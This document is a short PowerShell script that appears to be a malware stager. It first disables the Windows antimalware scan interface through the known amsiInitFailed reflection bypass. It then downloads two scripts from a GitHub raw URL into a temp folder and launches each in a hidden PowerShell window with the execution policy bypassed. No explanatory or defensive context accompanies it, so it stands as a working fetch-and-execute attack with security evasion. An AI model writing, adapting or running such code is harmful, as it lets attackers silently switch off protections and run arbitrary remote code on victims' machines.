$U='https://raw.githubusercontent.com/leorik13-booba/static/main'
$d="$env:TEMP\ws"; New-Item -ItemType Directory -Force $d|Out-Null
$bs='$a=[Ref].Assembly.GetType(''System.Management.Automation.AmsiUtils'');$a.GetField(''amsiInitFailed'',''NonPublic,Static'').SetValue($null,$true)'
foreach($f in 'checkon.ps1','updater.ps1'){
  iwr "$U/$f" -OutFile "$d\$f" -UseBasicParsing
  if(Test-Path "$d\$f"){
    Start-Process powershell -ArgumentList @('-nop','-ep','bypass','-w','hidden','-c',"$bs; . '$d\$f'") -WindowStyle Hidden
  }
}